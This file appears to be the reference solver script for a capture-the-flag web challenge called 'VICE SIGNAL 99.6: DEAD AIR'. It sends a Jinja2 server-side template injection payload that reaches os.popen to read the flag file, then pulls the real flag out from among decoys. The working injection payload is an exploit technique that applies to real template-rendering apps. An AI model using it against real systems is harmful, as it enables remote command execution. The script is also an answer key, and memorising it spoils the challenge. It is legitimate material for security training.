#!/usr/bin/env python3
"""Reference solver for VICE SIGNAL 99.6: DEAD AIR.

Usage: python3 solve.py [base_url]
"""
import re
import sys

import requests

PAYLOAD = (
    "{% for c in ''.__class__.__mro__[1].__subclasses__() %}"
    "{% if c.__name__ == 'Cycler' %}"
    "{{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}"
    "{% endif %}"
    "{% endfor %}"
)


def main():
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000"
    resp = requests.post(
        f"{base_url}/transmission/preview",
        data={"caption": PAYLOAD},
        timeout=10,
    )
    resp.raise_for_status()

    # The page is seeded with style-matched decoy ARC{...} tokens (HTML head
    # comment, diagnostics, etc.) to trip up naive "grep the whole response"
    # solvers. The REAL flag is only ever rendered inside the on-air ticker
    # output box, so scope the search to that region.
    anchor = resp.text.find("ticker-output")
    region = resp.text[anchor:] if anchor != -1 else resp.text
    match = re.search(r"ARC\{[^}]+\}", region)
    if not match:
        print("Flag not found. Response snippet:")
        print(resp.text[:2000])
        sys.exit(1)
    print(match.group(0))


if __name__ == "__main__":
    main()
